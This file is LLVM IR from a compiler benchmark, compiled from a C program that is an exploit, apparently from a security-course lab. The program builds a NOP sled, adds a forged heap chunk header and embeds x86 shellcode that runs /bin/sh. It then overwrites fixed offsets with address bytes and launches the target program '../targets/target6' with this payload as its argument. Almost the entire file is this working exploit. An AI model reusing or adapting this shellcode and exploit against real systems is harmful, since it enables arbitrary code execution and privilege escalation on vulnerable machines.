; ModuleID = '/xxx/compiler_gym/llvm-v0/benchmark/github-v0/contents/github-v0/23252.bc'
source_filename = "-"
target datalayout = "e-m:e-p270:32:32-p271:32:32-p272:64:64-i64:64-f80:128-n8:16:32:64-S128"
target triple = "x86_64-unknown-linux-gnu"

%struct._IO_FILE = type { i32, i8*, i8*, i8*, i8*, i8*, i8*, i8*, i8*, i8*, i8*, i8*, %struct._IO_marker*, %struct._IO_FILE*, i32, i32, i64, i16, i8, [1 x i8], i8*, i64, i8*, i8*, i8*, i8*, i64, i32, [20 x i8] }
%struct._IO_marker = type { %struct._IO_marker*, %struct._IO_FILE*, i32 }

@main.NOP = private unnamed_addr constant [2 x i8] c"\90\00", align 1
@main.freeBit = private unnamed_addr constant [5 x i8] c"\01\FF\FF\FF\00", align 1
@shellcode = internal global [46 x i8] c"\EB\1F^\89v\081\C0\88F\07\89F\0C\B0\0B\89\F3\8DN\08\8DV\0C\CD\801\DB\89\D8@\CD\80\E8\DC\FF\FF\FF/bin/sh\00", align 16
@.str = private unnamed_addr constant [19 x i8] c"../targets/target6\00", align 1
@stderr = external global %struct._IO_FILE*, align 8
@.str.1 = private unnamed_addr constant [16 x i8] c"execve failed.\0A\00", align 1

; Function Attrs: noinline nounwind optnone uwtable
define i32 @main() #0 {
  %1 = alloca i32, align 4
  %2 = alloca [3 x i8*], align 16
  %3 = alloca [1 x i8*], align 8
  %4 = alloca i32, align 4
  %5 = alloca [2 x i8], align 1
  %6 = alloca i8*, align 8
  %7 = alloca i32, align 4
  %8 = alloca [5 x i8], align 1
  store i32 0, i32* %1, align 4
  store i32 192, i32* %4, align 4
  %9 = bitcast [2 x i8]* %5 to i8*
  call void @llvm.memcpy.p0i8.p0i8.i64(i8* align 1 %9, i8* align 1 getelementptr inbounds ([2 x i8], [2 x i8]* @main.NOP, i32 0, i32 0), i64 2, i1 false)
  %10 = load i32, i32* %4, align 4
  %11 = zext i32 %10 to i64
  %12 = call i8* @llvm.stacksave()
  store i8* %12, i8** %6, align 8
  %13 = alloca i8, i64 %11, align 16
  %14 = load i32, i32* %4, align 4
  %15 = sext i32 %14 to i64
  call void @llvm.memset.p0i8.i64(i8* align 16 %13, i8 0, i64 %15, i1 false)
  store i32 0, i32* %7, align 4
  br label %16

16:                                               ; preds = %22, %0
  %17 = load i32, i32* %7, align 4
  %18 = icmp slt i32 %17, 4
  br i1 %18, label %19, label %25

19:                                               ; preds = %16
  %20 = getelementptr inbounds [2 x i8], [2 x i8]* %5, i32 0, i32 0
  %21 = call i8* @strcat(i8* %13, i8* %20) #1
  br label %22

22:                                               ; preds = %19
  %23 = load i32, i32* %7, align 4
  %24 = add nsw i32 %23, 1
  store i32 %24, i32* %7, align 4
  br label %16

25:                                               ; preds = %16
  %26 = bitcast [5 x i8]* %8 to i8*
  call void @llvm.memcpy.p0i8.p0i8.i64(i8* align 1 %26, i8* align 1 getelementptr inbounds ([5 x i8], [5 x i8]* @main.freeBit, i32 0, i32 0), i64 5, i1 false)
  %27 = getelementptr inbounds [5 x i8], [5 x i8]* %8, i32 0, i32 0
  %28 = call i8* @strcat(i8* %13, i8* %27) #1
  %29 = call i8* @strcat(i8* %13, i8* getelementptr inbounds ([46 x i8], [46 x i8]* @shellcode, i32 0, i32 0)) #1
  %30 = call i64 @strlen(i8* getelementptr inbounds ([46 x i8], [46 x i8]* @shellcode, i32 0, i32 0)) #6
  %31 = add i64 %30, 8
  %32 = trunc i64 %31 to i32
  store i32 %32, i32* %7, align 4
  br label %33

33:                                               ; preds = %41, %25
  %34 = load i32, i32* %7, align 4
  %35 = load i32, i32* %4, align 4
  %36 = icmp slt i32 %34, %35
  br i1 %36, label %37, label %44

37:                                               ; preds = %33
  %38 = load i32, i32* %7, align 4
  %39 = sext i32 %38 to i64
  %40 = getelementptr inbounds i8, i8* %13, i64 %39
  store i8 -112, i8* %40, align 1
  br label %41

41:                                               ; preds = %37
  %42 = load i32, i32* %7, align 4
  %43 = add nsw i32 %42, 1
  store i32 %43, i32* %7, align 4
  br label %33

44:                                               ; preds = %33
  %45 = getelementptr inbounds i8, i8* %13, i64 72
  store i8 40, i8* %45, align 8
  %46 = getelementptr inbounds i8, i8* %13, i64 73
  store i8 -18, i8* %46, align 1
  %47 = getelementptr inbounds i8, i8* %13, i64 74
  store i8 4, i8* %47, align 2
  %48 = getelementptr inbounds i8, i8* %13, i64 75
  store i8 1, i8* %48, align 1
  %49 = getelementptr inbounds i8, i8* %13, i64 76
  store i8 104, i8* %49, align 4
  %50 = getelementptr inbounds i8, i8* %13, i64 77
  store i8 30, i8* %50, align 1
  %51 = getelementptr inbounds i8, i8* %13, i64 78
  store i8 34, i8* %51, align 2
  %52 = getelementptr inbounds i8, i8* %13, i64 79
  store i8 32, i8* %52, align 1
  %53 = getelementptr inbounds [3 x i8*], [3 x i8*]* %2, i64 0, i64 0
  store i8* getelementptr inbounds ([19 x i8], [19 x i8]* @.str, i32 0, i32 0), i8** %53, align 16
  %54 = getelementptr inbounds [3 x i8*], [3 x i8*]* %2, i64 0, i64 1
  store i8* %13, i8** %54, align 8
  %55 = getelementptr inbounds [3 x i8*], [3 x i8*]* %2, i64 0, i64 2
  store i8* null, i8** %55, align 16
  %56 = getelementptr inbounds [1 x i8*], [1 x i8*]* %3, i64 0, i64 0
  store i8* null, i8** %56, align 8
  %57 = getelementptr inbounds [3 x i8*], [3 x i8*]* %2, i32 0, i32 0
  %58 = getelementptr inbounds [1 x i8*], [1 x i8*]* %3, i32 0, i32 0
  %59 = call i32 (i8*, i8**, i8**, ...) bitcast (i32 (...)* @execve to i32 (i8*, i8**, i8**, ...)*)(i8* getelementptr inbounds ([19 x i8], [19 x i8]* @.str, i32 0, i32 0), i8** %57, i8** %58)
  %60 = icmp sgt i32 0, %59
  br i1 %60, label %61, label %64

61:                                               ; preds = %44
  %62 = load %struct._IO_FILE*, %struct._IO_FILE** @stderr, align 8
  %63 = call i32 (%struct._IO_FILE*, i8*, ...) @fprintf(%struct._IO_FILE* %62, i8* getelementptr inbounds ([16 x i8], [16 x i8]* @.str.1, i32 0, i32 0))
  br label %64

64:                                               ; preds = %61, %44
  store i32 0, i32* %1, align 4
  %65 = load i8*, i8** %6, align 8
  call void @llvm.stackrestore(i8* %65)
  %66 = load i32, i32* %1, align 4
  ret i32 %66
}

; Function Attrs: nounwind
declare i8* @llvm.stacksave() #1

; Function Attrs: nounwind
declare i8* @strcat(i8*, i8*) #2

; Function Attrs: nounwind readonly
declare i64 @strlen(i8*) #3

declare i32 @execve(...) #4

declare i32 @fprintf(%struct._IO_FILE*, i8*, ...) #4

; Function Attrs: nounwind
declare void @llvm.stackrestore(i8*) #1

; Function Attrs: argmemonly nounwind willreturn
declare void @llvm.memcpy.p0i8.p0i8.i64(i8* noalias nocapture writeonly, i8* noalias nocapture readonly, i64, i1 immarg) #5

; Function Attrs: argmemonly nounwind willreturn
declare void @llvm.memset.p0i8.i64(i8* nocapture writeonly, i8, i64, i1 immarg) #5

attributes #0 = { noinline nounwind optnone uwtable "correctly-rounded-divide-sqrt-fp-math"="false" "disable-tail-calls"="false" "frame-pointer"="all" "less-precise-fpmad"="false" "no-infs-fp-math"="false" "no-jump-tables"="false" "no-nans-fp-math"="false" "no-signed-zeros-fp-math"="false" "no-trapping-math"="false" "stack-protector-buffer-size"="8" "target-cpu"="x86-64" "target-features"="+fxsr,+mmx,+sse,+sse2,+x87" "unsafe-fp-math"="false" "use-soft-float"="false" }
attributes #1 = { nounwind }
attributes #2 = { nounwind "correctly-rounded-divide-sqrt-fp-math"="false" "disable-tail-calls"="false" "frame-pointer"="all" "less-precise-fpmad"="false" "no-infs-fp-math"="false" "no-nans-fp-math"="false" "no-signed-zeros-fp-math"="false" "no-trapping-math"="false" "stack-protector-buffer-size"="8" "target-cpu"="x86-64" "target-features"="+fxsr,+mmx,+sse,+sse2,+x87" "unsafe-fp-math"="false" "use-soft-float"="false" }
attributes #3 = { nounwind readonly "correctly-rounded-divide-sqrt-fp-math"="false" "disable-tail-calls"="false" "frame-pointer"="all" "less-precise-fpmad"="false" "no-infs-fp-math"="false" "no-nans-fp-math"="false" "no-signed-zeros-fp-math"="false" "no-trapping-math"="false" "stack-protector-buffer-size"="8" "target-cpu"="x86-64" "target-features"="+fxsr,+mmx,+sse,+sse2,+x87" "unsafe-fp-math"="false" "use-soft-float"="false" }
attributes #4 = { "correctly-rounded-divide-sqrt-fp-math"="false" "disable-tail-calls"="false" "frame-pointer"="all" "less-precise-fpmad"="false" "no-infs-fp-math"="false" "no-nans-fp-math"="false" "no-signed-zeros-fp-math"="false" "no-trapping-math"="false" "stack-protector-buffer-size"="8" "target-cpu"="x86-64" "target-features"="+fxsr,+mmx,+sse,+sse2,+x87" "unsafe-fp-math"="false" "use-soft-float"="false" }
attributes #5 = { argmemonly nounwind willreturn }
attributes #6 = { nounwind readonly }

!llvm.module.flags = !{!0}
!llvm.ident = !{!1}

!0 = !{i32 1, !"wchar_size", i32 4}
!1 = !{!"clang version 6.0.0 (tags/RELEASE_600/final)"}
